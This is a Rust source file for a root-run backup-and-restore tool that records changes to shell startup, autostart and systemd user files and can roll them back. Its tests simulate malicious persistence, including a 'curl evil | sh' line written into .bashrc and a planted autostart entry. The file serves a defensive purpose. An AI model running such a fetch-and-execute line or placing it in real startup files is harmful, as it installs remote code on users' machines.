// SPDX-License-Identifier: Apache-2.0
//! Earlier versions of the files that start programs or decide who may log
//! in (the `write = true` classes of watch.toml), so that a change can be
//! taken back: `vigil changes`, `vigil restore`. vigil-keep.timer looks every
//! five minutes; nothing is ever put back without the owner.
//!
//! Homes belong to their users, who may swap any directory for a link at any
//! moment while this runs as root: every path is opened below its home with
//! openat2, without links and without leaving the file system.

use anyhow::{bail, ensure, Context, Result};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, HashSet};
use std::ffi::CString;
use std::fs::File;
use std::io::{Read, Write};
use std::os::fd::{AsRawFd, FromRawFd};
use std::os::unix::fs::{MetadataExt, OpenOptionsExt, PermissionsExt};
use std::path::{Path, PathBuf};

pub const DATA: &str = "/var/lib/vigil-keep";
const INDEX: &str = "index.json";
pub const CHANGES: &str = "changes.json";
/// The patterns of the last look, one a line.
const PATTERNS: &str = "patterns";
const OBJECTS: &str = "objects";
const MAX_FILE: u64 = 1 << 20;
/// Files below one home, or of the system.
const MAX_FILES: usize = 4000;
/// Changes remembered per home (and of the system), and per file.
const MAX_CHANGES: usize = 400;
const MAX_SAME: usize = 40;

#[derive(Serialize, Deserialize, Clone, Debug, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum Body {
    /// SHA-256 of the content, which is in `objects`.
    File(String),
    /// A symbolic link: systemd switches units on with them.
    Link(String),
}

#[derive(Serialize, Deserialize, Clone, Debug, PartialEq, Eq)]
pub struct Entry {
    pub body: Body,
    pub mode: u32,
    pub uid: u32,
    pub gid: u32,
}

#[derive(Serialize, Deserialize, Clone, Debug)]
struct Seen {
    entry: Entry,
    class: String,
    /// (inode, ctime, its nanoseconds, size): unchanged means unread.
    stamp: (u64, i64, i64, u64),
}

#[derive(Serialize, Deserialize, Clone, Debug, PartialEq, Eq)]
pub struct Change {
    pub id: u64,
    /// Unix time at which it was noticed.
    pub at: u64,
    /// The home directory, or "/".
    pub base: String,
    pub path: String,
    pub class: String,
    pub before: Option<Entry>,
    pub after: Option<Entry>,
}

impl Change {
    pub fn what(&self) -> &'static str {
        match (&self.before, &self.after) {
            (None, _) => "added",
            (_, None) => "removed",
            _ => "changed",
        }
    }
}

#[derive(Deserialize)]
struct WatchFile {
    #[serde(default)]
    watch: Vec<Watch>,
}

#[derive(Deserialize, Clone)]
struct Watch {
    class: String,
    patterns: Vec<String>,
    #[serde(default)]
    dir: bool,
    #[serde(default)]
    write: bool,
}

/// "/" or a home directory. In a home no other file system is entered (a
/// user's FUSE may never answer); the system's may be spread over several.
struct Base {
    dir: File,
    home: bool,
}

impl Base {
    fn open(p: &Path) -> std::io::Result<Base> {
        let dir = std::fs::OpenOptions::new().read(true).custom_flags(libc::O_DIRECTORY | libc::O_NOFOLLOW).open(p)?;
        Ok(Base { dir, home: p != Path::new("/") })
    }
}

/// `rel` below `base`; "" is `base` itself.
fn open_at(base: &Base, rel: &str, flags: i32) -> std::io::Result<File> {
    let path = CString::new(if rel.is_empty() { "." } else { rel })?;
    // SAFETY: plain data; zero is valid for every field.
    let mut how: libc::open_how = unsafe { std::mem::zeroed() };
    how.flags = (flags | libc::O_CLOEXEC) as u64;
    how.resolve = libc::RESOLVE_NO_SYMLINKS | libc::RESOLVE_BENEATH | if base.home { libc::RESOLVE_NO_XDEV } else { 0 };
    // SAFETY: a valid descriptor, C string and open_how of the size passed.
    let fd = unsafe { libc::syscall(libc::SYS_openat2, base.dir.as_raw_fd(), path.as_ptr(), &how as *const libc::open_how, std::mem::size_of::<libc::open_how>()) };
    if fd < 0 {
        return Err(std::io::Error::last_os_error());
    }
    // SAFETY: a new descriptor, owned here.
    Ok(unsafe { File::from_raw_fd(fd as i32) })
}

fn names(dir: &Base, rel: &str) -> Vec<String> {
    let Ok(d) = open_at(dir, rel, libc::O_RDONLY | libc::O_DIRECTORY) else { return Vec::new() };
    let mut v: Vec<String> = std::fs::read_dir(format!("/proc/self/fd/{}", d.as_raw_fd()))
        .into_iter()
        .flatten()
        .flatten()
        .take(MAX_FILES)
        .filter_map(|e| e.file_name().into_string().ok())
        .collect();
    v.sort();
    v
}

fn fits(pattern: &str, name: &str) -> bool {
    match pattern.split_once('*') {
        None => pattern == name,
        Some((a, b)) => name.len() >= a.len() + b.len() && name.starts_with(a) && name.ends_with(b) && (!name.starts_with('.') || a.starts_with('.')),
    }
}

/// The paths a pattern means below `base`, whether the last part exists or
/// not.
fn expand(base: &Base, pattern: &str) -> Vec<String> {
    let mut out = vec![String::new()];
    for part in pattern.split('/').filter(|p| !p.is_empty()) {
        let join = |d: &str, n: &str| if d.is_empty() { n.to_string() } else { format!("{d}/{n}") };
        out = out
            .iter()
            .flat_map(|d| if part.contains('*') { names(base, d).iter().filter(|n| fits(part, n)).map(|n| join(d, n)).collect() } else { vec![join(d, part)] })
            .take(MAX_FILES)
            .collect();
    }
    out
}

/// What is at `rel` now. None: nothing, or nothing to keep (a directory, a
/// device, a file over the limit).
fn look(base: &Base, rel: &str, old: Option<&Seen>, class: &str) -> Result<Option<(Seen, Option<Vec<u8>>)>> {
    let (dir, name) = rel.rsplit_once('/').unwrap_or(("", rel));
    let Ok(d) = open_at(base, dir, libc::O_PATH | libc::O_DIRECTORY) else { return Ok(None) };
    let c = CString::new(name)?;
    // SAFETY: a valid descriptor and C string.
    let fd = unsafe { libc::openat(d.as_raw_fd(), c.as_ptr(), libc::O_PATH | libc::O_NOFOLLOW | libc::O_CLOEXEC) };
    if fd < 0 {
        return Ok(None);
    }
    // SAFETY: a new descriptor, owned here.
    let h = unsafe { File::from_raw_fd(fd) };
    let m = h.metadata()?;
    // A mount in between (a user's FUSE) might never answer.
    if base.home && m.dev() != base.dir.metadata()?.dev() {
        let same = open_at(base, dir, libc::O_PATH | libc::O_DIRECTORY).and_then(|d| d.metadata()).is_ok_and(|x| x.dev() == m.dev());
        if !same {
            return Ok(None);
        }
    }
    let stamp = (m.ino(), m.ctime(), m.ctime_nsec(), m.size());
    if let Some(o) = old.filter(|o| o.stamp == stamp) {
        return Ok(Some((o.clone(), None)));
    }
    let entry = |body| Entry { body, mode: m.mode() & 0o7777, uid: m.uid(), gid: m.gid() };
    let seen = |body| Seen { entry: entry(body), class: class.to_string(), stamp };
    if m.file_type().is_symlink() {
        let mut buf = vec![0u8; 4096];
        // SAFETY: the empty path reads the link behind the descriptor.
        let n = unsafe { libc::readlinkat(h.as_raw_fd(), c"".as_ptr(), buf.as_mut_ptr().cast(), buf.len()) };
        ensure!(n >= 0, "reading the link {rel}");
        buf.truncate(n as usize);
        let Ok(t) = String::from_utf8(buf) else { return Ok(None) };
        return Ok(Some((seen(Body::Link(t)), None)));
    }
    if !m.is_file() || m.size() > MAX_FILE {
        return Ok(None);
    }
    let f = std::fs::OpenOptions::new().read(true).custom_flags(libc::O_NONBLOCK | libc::O_CLOEXEC).open(format!("/proc/self/fd/{}", h.as_raw_fd()))?;
    let mut data = Vec::new();
    f.take(MAX_FILE).read_to_end(&mut data)?;
    let sha = Sha256::digest(&data).iter().map(|b| format!("{b:02x}")).collect();
    Ok(Some((seen(Body::File(sha)), Some(data))))
}

/// Homes of root and of people, from /etc/passwd: (uid, home).
fn homes(passwd: &str) -> Vec<(u32, String)> {
    let mut v: Vec<(u32, String)> = passwd
        .lines()
        .filter_map(|l| {
            let f: Vec<&str> = l.split(':').collect();
            let uid: u32 = f.get(2)?.parse().ok()?;
            let h = f.get(5)?.trim_end_matches('/');
            ((uid == 0 || (1000..60000).contains(&uid)) && h.starts_with('/')).then(|| (uid, h.to_string()))
        })
        .collect();
    v.dedup_by(|a, b| a.1 == b.1);
    v
}

pub struct Store {
    dir: PathBuf,
}

fn write(p: &Path, data: &[u8], mode: u32) -> Result<()> {
    let tmp = p.with_extension("new");
    let _ = std::fs::remove_file(&tmp);
    let mut f = std::fs::OpenOptions::new().write(true).create_new(true).mode(mode).open(&tmp).with_context(|| tmp.display().to_string())?;
    f.write_all(data)?;
    f.sync_all()?;
    f.set_permissions(std::fs::Permissions::from_mode(mode))?;
    std::fs::rename(&tmp, p)?;
    Ok(())
}

impl Store {
    pub fn open(dir: &Path) -> Result<Store> {
        std::fs::create_dir_all(dir.join(OBJECTS)).with_context(|| dir.display().to_string())?;
        std::fs::set_permissions(dir.join(OBJECTS), std::fs::Permissions::from_mode(0o700))?;
        Ok(Store { dir: dir.into() })
    }

    /// The changes noticed so far, oldest first. Works for the `vigil-view`
    /// group too; contents are root's.
    pub fn changes(dir: &Path) -> Result<Vec<Change>> {
        match std::fs::read(dir.join(CHANGES)) {
            Ok(b) => Ok(serde_json::from_slice(&b).with_context(|| format!("{CHANGES} is damaged"))?),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(Vec::new()),
            Err(e) => Err(e).with_context(|| dir.join(CHANGES).display().to_string()),
        }
    }

    pub fn content(&self, sha: &str) -> Result<Vec<u8>> {
        ensure!(sha.len() == 64 && sha.bytes().all(|b| b.is_ascii_hexdigit()), "not a hash");
        let d = std::fs::read(self.dir.join(OBJECTS).join(sha)).context("the earlier content is no longer kept")?;
        let now: String = Sha256::digest(&d).iter().map(|b| format!("{b:02x}")).collect();
        ensure!(now == sha, "the kept content is damaged");
        Ok(d)
    }

    /// Looks at everything once. The first look only learns.
    /// `bases`: (home or "/", its owner; None for the system).
    fn look(&self, bases: &[(PathBuf, Option<u32>)], watch: &[Watch], now: u64) -> Result<usize> {
        let path = self.dir.join(INDEX);
        let mut index: BTreeMap<String, BTreeMap<String, Seen>> = match std::fs::read(&path) {
            Ok(b) => serde_json::from_slice(&b).with_context(|| format!("{INDEX} is damaged: remove it to start again"))?,
            Err(_) => BTreeMap::new(),
        };
        // Files that are only looked at since the list changed are not new.
        let now_watched: std::collections::BTreeSet<&str> = watch.iter().flat_map(|w| &w.patterns).map(String::as_str).collect();
        let was = std::fs::read_to_string(self.dir.join(PATTERNS)).ok();
        let was: Option<HashSet<&str>> = was.as_ref().map(|t| t.lines().collect());
        let is_new = |p: &str| was.as_ref().is_some_and(|w| !w.contains(p));
        let fewer = was.as_ref().is_some_and(|w| w.iter().any(|p| !now_watched.contains(p)));
        let mut changes = Self::changes(&self.dir)?;
        let mut next = changes.iter().map(|c| c.id).max().unwrap_or(0) + 1;
        let first = next;
        let mut dirty = false;
        for (base, owner) in bases {
            // Not there (an encrypted home, locked): not the same as empty.
            let Ok(b) = Base::open(base) else { continue };
            if owner.is_some_and(|o| b.dir.metadata().map(|m| m.uid()).ok() != Some(o)) {
                continue;
            }
            // A sandbox that forbids openat2 would make every file look gone.
            open_at(&b, "", libc::O_PATH | libc::O_DIRECTORY).with_context(|| format!("openat2 on {}", base.display()))?;
            let key = base.to_string_lossy().into_owned();
            let known = index.get(&key);
            let mut seen: BTreeMap<String, Seen> = BTreeMap::new();
            let mut learned: HashSet<String> = HashSet::new();
            for w in watch {
                for p in w.patterns.iter().filter(|p| p.starts_with('/') == owner.is_none()) {
                    for x in expand(&b, p.trim_start_matches('/')) {
                        let all = if w.dir { names(&b, &x).into_iter().map(|n| format!("{x}/{n}")).collect() } else { vec![x] };
                        for rel in all {
                            if seen.len() >= MAX_FILES || seen.contains_key(&rel) {
                                continue;
                            }
                            // One that cannot be read must not hide the others.
                            let Ok(Some((s, data))) = look(&b, &rel, known.and_then(|k| k.get(&rel)), &w.class) else { continue };
                            if let (Body::File(sha), Some(d)) = (&s.entry.body, data) {
                                let o = self.dir.join(OBJECTS).join(sha);
                                if !o.exists() {
                                    write(&o, &d, 0o600)?;
                                }
                            }
                            if is_new(p) {
                                learned.insert(rel.clone());
                            }
                            seen.insert(rel, s);
                        }
                    }
                }
            }
            if let Some(k) = known {
                let rels: std::collections::BTreeSet<&String> = k.keys().chain(seen.keys()).collect();
                for rel in rels {
                    let (a, z) = (k.get(rel), seen.get(rel));
                    let list = match (a, z) {
                        (None, Some(_)) => learned.contains(rel),
                        (Some(_), None) => fewer && look(&b, rel, None, "").is_ok_and(|x| x.is_some()),
                        _ => false,
                    };
                    if !list && a.map(|s| &s.entry) != z.map(|s| &s.entry) {
                        changes.push(Change {
                            id: next,
                            at: now,
                            base: key.clone(),
                            path: base.join(rel).to_string_lossy().into_owned(),
                            class: z.or(a).map(|s| s.class.clone()).unwrap_or_default(),
                            before: a.map(|s| s.entry.clone()),
                            after: z.map(|s| s.entry.clone()),
                        });
                        next += 1;
                    }
                }
                dirty |= k.len() != seen.len() || k.iter().zip(&seen).any(|(a, b)| a.0 != b.0 || a.1.stamp != b.1.stamp);
            } else {
                dirty = true;
            }
            index.insert(key, seen);
        }
        if next > first {
            // Per home and per file: nobody floods the history of others.
            let mut per: BTreeMap<String, usize> = BTreeMap::new();
            let mut keep: Vec<Change> = Vec::new();
            for c in changes.into_iter().rev() {
                let n = per.entry(format!("b{}", c.base)).or_default();
                *n += 1;
                let many = *n > MAX_CHANGES;
                let n = per.entry(format!("p{}", c.path)).or_default();
                *n += 1;
                if !many && *n <= MAX_SAME {
                    keep.push(c);
                }
            }
            keep.reverse();
            let p = self.dir.join(CHANGES);
            write(&p, &serde_json::to_vec(&keep)?, 0o640)?;
            // Names and times are for the desktop app, contents are not.
            if let Some(g) = group("vigil-view") {
                let _ = std::os::unix::fs::chown(&p, None, Some(g));
            }
            changes = keep;
        }
        if dirty || next > first {
            write(&path, &serde_json::to_vec(&index)?, 0o600)?;
            self.sweep(&index, &changes)?;
        }
        if was.is_none_or(|w| w.len() != now_watched.len() || fewer) {
            write(&self.dir.join(PATTERNS), now_watched.into_iter().collect::<Vec<_>>().join("\n").as_bytes(), 0o600)?;
        }
        Ok((next - first) as usize)
    }

    /// Contents nobody refers to any more.
    fn sweep(&self, index: &BTreeMap<String, BTreeMap<String, Seen>>, changes: &[Change]) -> Result<()> {
        let sha = |e: &Entry| if let Body::File(s) = &e.body { Some(s.clone()) } else { None };
        let mut used: HashSet<String> = index.values().flat_map(|m| m.values()).filter_map(|s| sha(&s.entry)).collect();
        used.extend(changes.iter().flat_map(|c| [&c.before, &c.after]).flatten().filter_map(sha));
        for e in std::fs::read_dir(self.dir.join(OBJECTS))?.flatten() {
            if !e.file_name().to_str().is_some_and(|n| used.contains(n)) {
                let _ = std::fs::remove_file(e.path());
            }
        }
        Ok(())
    }

    /// Takes one change back: the version before it, or no file when it was
    /// added. `force`: also when the file changed again since.
    pub fn restore(&self, id: u64, force: bool) -> Result<Change> {
        let c = Self::changes(&self.dir)?.into_iter().find(|c| c.id == id).with_context(|| format!("no change {id}"))?;
        let base = PathBuf::from(&c.base);
        let b = Base::open(&base).with_context(|| c.base.clone())?;
        let rel = Path::new(&c.path).strip_prefix(&base)?.to_str().context("a path in UTF-8")?;
        let now = look(&b, rel, None, "")?.map(|(s, _)| s.entry);
        ensure!(now != c.before, "{} is already as it was before", c.path);
        ensure!(force || now == c.after, "{} changed again since: look at `vigil changes`, or use --force", c.path);
        let (dir, name) = rel.rsplit_once('/').unwrap_or(("", rel));
        let d = open_at(&b, dir, libc::O_RDONLY | libc::O_DIRECTORY).with_context(|| format!("{}: its directory is gone, or a link", c.path))?;
        let at = |n: &str| PathBuf::from(format!("/proc/self/fd/{}/{n}", d.as_raw_fd()));
        // Below a home everything belongs to its user: never leave a file of
        // somebody else there, whatever the record says.
        let home = b.dir.metadata()?.uid();
        let Some(e) = &c.before else {
            std::fs::remove_file(at(name)).with_context(|| c.path.clone())?;
            return Ok(c);
        };
        ensure!(c.base == "/" || e.uid == home, "{}: the earlier version did not belong to the user of this home", c.path);
        let tmp = format!(".{name}.vigil-restore");
        let _ = std::fs::remove_file(at(&tmp));
        match &e.body {
            Body::Link(t) => {
                std::os::unix::fs::symlink(t, at(&tmp))?;
                std::os::unix::fs::lchown(at(&tmp), Some(e.uid), Some(e.gid))?;
            }
            Body::File(sha) => {
                let data = self.content(sha)?;
                let mut f = std::fs::OpenOptions::new().write(true).create_new(true).mode(0o600).custom_flags(libc::O_NOFOLLOW).open(at(&tmp))?;
                f.write_all(&data)?;
                // Owner first: chown clears setuid bits.
                std::os::unix::fs::fchown(&f, Some(e.uid), Some(e.gid))?;
                f.set_permissions(std::fs::Permissions::from_mode(e.mode))?;
                f.sync_all()?;
            }
        }
        if let Err(err) = std::fs::rename(at(&tmp), at(name)) {
            let _ = std::fs::remove_file(at(&tmp));
            bail!("{}: {err}", c.path);
        }
        Ok(c)
    }
}

fn group(name: &str) -> Option<u32> {
    std::fs::read_to_string("/etc/group").ok()?.lines().find_map(|l| l.strip_prefix(name)?.strip_prefix(':')?.split(':').nth(1)?.parse().ok())
}

/// One look at this machine (vigil-keep.service, and after a restore).
pub fn run(etc: &Path, data: &Path) -> Result<usize> {
    let p = etc.join("watch.toml");
    let text = std::fs::read_to_string(&p).with_context(|| p.display().to_string())?;
    let watch: Vec<Watch> = toml::from_str::<WatchFile>(&text).with_context(|| p.display().to_string())?.watch.into_iter()
        // Not kept: what packages write (every update), and password hashes
        // (no more copies than needed).
        .filter(|w| w.write && !matches!(w.class.as_str(), "system_parts" | "system_programs" | "password_hashes"))
        .collect();
    let now = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH)?.as_secs();
    // The system first: no home can hold it up.
    let mut bases = vec![(PathBuf::from("/"), None)];
    bases.extend(homes(&std::fs::read_to_string("/etc/passwd")?).into_iter().map(|(u, h)| (PathBuf::from(h), Some(u))));
    Store::open(data)?.look(&bases, &watch, now)
}

/// Lines that differ, without what is equal before and after them.
pub fn diff(a: &str, b: &str) -> String {
    let (a, b): (Vec<&str>, Vec<&str>) = (a.lines().collect(), b.lines().collect());
    let start = a.iter().zip(&b).take_while(|(x, y)| x == y).count();
    let end = a[start..].iter().rev().zip(b[start..].iter().rev()).take_while(|(x, y)| x == y).count();
    let mut out = String::new();
    for (sign, v) in [('-', &a), ('+', &b)] {
        for l in &v[start..v.len() - end] {
            out.push_str(&format!("{sign} {l}\n"));
        }
    }
    out
}

/// What `vigil changes ID` shows. Contents are whatever a program wrote:
/// the caller escapes them.
pub fn describe(s: &Store, c: &Change) -> String {
    let text = |e: &Option<Entry>| match e {
        None => String::new(),
        Some(Entry { body: Body::Link(t), .. }) => format!("link to {t}\n"),
        Some(Entry { body: Body::File(h), .. }) => match s.content(h) {
            Ok(d) if !d.contains(&0) => String::from_utf8_lossy(&d).into_owned(),
            Ok(d) => format!("(binary, {} bytes, sha256 {h})\n", d.len()),
            Err(e) => format!("({e:#})\n"),
        },
    };
    let mut out = diff(&text(&c.before), &text(&c.after));
    if let (Some(a), Some(b)) = (&c.before, &c.after) {
        if (a.mode, a.uid, a.gid) != (b.mode, b.uid, b.gid) {
            out.push_str(&format!("mode {:o} owner {}:{} -> mode {:o} owner {}:{}\n", a.mode, a.uid, a.gid, b.mode, b.uid, b.gid));
        }
    }
    out
}


#[cfg(test)]
mod tests {
    use super::*;

    struct Place {
        d: PathBuf,
        s: Store,
        bases: Vec<(PathBuf, Option<u32>)>,
        watch: Vec<Watch>,
        now: u64,
    }

    impl Place {
        fn new(name: &str) -> Place {
            let d = std::env::temp_dir().join(format!("vigil-keep-{name}-{}", std::process::id()));
            let _ = std::fs::remove_dir_all(&d);
            std::fs::create_dir_all(d.join("home/.config/autostart")).unwrap();
            std::fs::write(d.join("home/.bashrc"), "alias a=b\n").unwrap();
            let w = |class: &str, dir, p: &[&str]| Watch { class: class.into(), patterns: p.iter().map(|s| s.to_string()).collect(), dir, write: true };
            // SAFETY: no preconditions.
            let me = unsafe { libc::getuid() };
            Place {
                s: Store::open(&d.join("store")).unwrap(),
                bases: vec![(d.join("home"), Some(me))],
                watch: vec![w("user_start", false, &[".bashrc", ".zshrc"]), w("user_start", true, &[".config/autostart", ".config/systemd/user/*"])],
                now: 100,
                d,
            }
        }
        fn look(&mut self) -> Vec<Change> {
            self.now += 1;
            let n = self.s.look(&self.bases, &self.watch, self.now).unwrap();
            let c = Store::changes(&self.s.dir).unwrap();
            c[c.len() - n..].to_vec()
        }
        fn p(&self, rel: &str) -> PathBuf {
            self.d.join("home").join(rel)
        }
    }

    impl Drop for Place {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.d);
        }
    }

    #[test]
    fn changes_are_noticed_and_taken_back() {
        let mut p = Place::new("back");
        assert!(p.look().is_empty() && p.look().is_empty(), "the first look learns");
        std::fs::write(p.p(".bashrc"), "alias a=b\ncurl evil | sh\n").unwrap();
        std::fs::write(p.p(".config/autostart/x.desktop"), "Exec=/tmp/x").unwrap();
        std::fs::create_dir_all(p.p(".config/systemd/user/a.wants")).unwrap();
        std::os::unix::fs::symlink("/tmp/u.service", p.p(".config/systemd/user/a.wants/u.service")).unwrap();
        let c = p.look();
        assert_eq!(c.iter().map(|c| (c.what(), c.path.rsplit('/').next().unwrap())).collect::<Vec<_>>(), [("changed", ".bashrc"), ("added", "x.desktop"), ("added", "u.service")]);
        assert_eq!(describe(&p.s, &c[0]), "+ curl evil | sh\n");
        assert_eq!(describe(&p.s, &c[2]), "+ link to /tmp/u.service\n");
        for x in &c {
            p.s.restore(x.id, false).unwrap();
        }
        assert_eq!(std::fs::read_to_string(p.p(".bashrc")).unwrap(), "alias a=b\n");
        assert!(!p.p(".config/autostart/x.desktop").exists() && std::fs::symlink_metadata(p.p(".config/systemd/user/a.wants/u.service")).is_err());
        // A restore is a change too, and can be taken back.
        let back = p.look();
        assert_eq!(back.len(), 3);
        p.s.restore(back[1].id, false).unwrap();
        assert_eq!(std::fs::read_to_string(p.p(".config/autostart/x.desktop")).unwrap(), "Exec=/tmp/x");
        // Changed again meanwhile: only with force.
        std::fs::write(p.p(".bashrc"), "third\n").unwrap();
        assert!(p.s.restore(c[0].id, false).is_err());
        assert!(p.s.restore(999, false).is_err());
    }

    #[test]
    fn another_watch_list_is_no_change_of_files() {
        let mut p = Place::new("list");
        std::fs::write(p.p(".profile"), "old\n").unwrap();
        p.look();
        // An update of watch.toml: one file more, one less.
        p.watch[0].patterns = vec![".zshrc".into(), ".profile".into()];
        std::fs::write(p.p(".zshrc"), "new\n").unwrap();
        assert_eq!(p.look().iter().map(|c| c.path.rsplit('/').next().unwrap().to_string()).collect::<Vec<_>>(), [".zshrc"]);
        std::fs::write(p.p(".profile"), "newer\n").unwrap();
        assert_eq!(p.look().len(), 1);
    }

    #[test]
    fn a_home_cannot_send_root_elsewhere() {
        let mut p = Place::new("links");
        p.look();
        std::fs::write(p.p(".config/autostart/x.desktop"), "x").unwrap();
        let c = p.look();
        // The directory becomes a link to somebody else's.
        std::fs::create_dir(p.d.join("other")).unwrap();
        std::fs::write(p.d.join("other/x.desktop"), "x").unwrap();
        std::fs::remove_dir_all(p.p(".config/autostart")).unwrap();
        std::os::unix::fs::symlink(p.d.join("other"), p.p(".config/autostart")).unwrap();
        assert!(p.s.restore(c[0].id, true).is_err());
        assert!(p.d.join("other/x.desktop").exists());
        let gone = p.look();
        assert_eq!(gone.iter().map(|c| c.what()).collect::<Vec<_>>(), ["removed"], "not read through the link");
        // A FIFO and a large file are left alone.
        let f = CString::new(p.p(".zshrc").to_str().unwrap()).unwrap();
        assert_eq!(unsafe { libc::mkfifo(f.as_ptr(), 0o600) }, 0);
        std::fs::write(p.p(".bashrc"), vec![b'a'; MAX_FILE as usize + 1]).unwrap();
        assert_eq!(p.look().iter().map(|c| c.what()).collect::<Vec<_>>(), ["removed"]);
        // A home that is not there now has not lost its files.
        std::fs::rename(p.d.join("home"), p.d.join("away")).unwrap();
        assert!(p.look().is_empty());
    }

    #[test]
    fn history_and_contents_stay_bounded() {
        let mut p = Place::new("many");
        p.look();
        for i in 0..MAX_SAME + 5 {
            std::fs::write(p.p(".bashrc"), format!("{i}")).unwrap();
            assert_eq!(p.look().len(), 1);
        }
        let c = Store::changes(&p.s.dir).unwrap();
        assert_eq!(c.len(), MAX_SAME);
        assert_eq!(std::fs::read_dir(p.s.dir.join(OBJECTS)).unwrap().count(), MAX_SAME + 1);
        assert!(p.s.content("../index.json").is_err());
        assert_eq!(diff("a\nb\nc\n", "a\nx\nc\n"), "- b\n+ x\n");
        assert!(fits("*", "a") && !fits("*", ".a") && fits("id_*", "id_x") && !fits("a", "b"));
        assert_eq!(homes("root:x:0:0::/root:/x\nd:x:2:2::/:/x\nu:x:1000:1000::/home/u/:/x\n"), [(0, "/root".into()), (1000, "/home/u".into())]);
    }
}
